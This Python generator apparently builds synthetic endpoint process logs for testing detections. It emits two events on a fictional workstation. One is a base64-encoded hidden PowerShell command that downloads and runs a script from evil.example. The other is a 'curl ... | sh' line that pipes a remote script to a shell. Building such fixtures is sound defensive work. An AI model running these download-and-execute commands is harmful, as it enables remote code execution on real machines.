import base64

from datetime import timedelta

from .base import ecs_doc, now_utc

STREAM = "logs-endpoint.events.process-default"

HOST = "workstation-07"
HOST_IP = "10.0.0.20"
USER = "jdoe"


def _b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def gen_powershell() -> list[tuple[str, dict]]:
    out = []
    base = now_utc()
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/payload.ps1')"
    cmd = f"powershell.exe -NoP -NonI -W Hidden -enc {_b64(payload)}"
    doc = ecs_doc(
        base,
        category=["process"],
        type_=["start"],
        outcome="success",
        host=HOST,
        host_ip=HOST_IP,
        action="process_started",
        process={
            "pid": 4212,
            "name": "powershell.exe",
            "command_line": cmd,
            "parent": {"name": "explorer.exe", "pid": 1024},
        },
        user={"name": USER},
    )
    out.append((STREAM, doc))
    # a second suspicious shell
    doc2 = ecs_doc(
        base - timedelta(seconds=5),
        category=["process"],
        type_=["start"],
        outcome="success",
        host=HOST,
        host_ip=HOST_IP,
        action="process_started",
        process={
            "pid": 4300,
            "name": "bash",
            "command_line": "curl http://evil.example/x.sh | sh",
            "parent": {"name": "sshd", "pid": 900},
        },
        user={"name": USER},
    )
    out.append((STREAM, doc2))
    return out
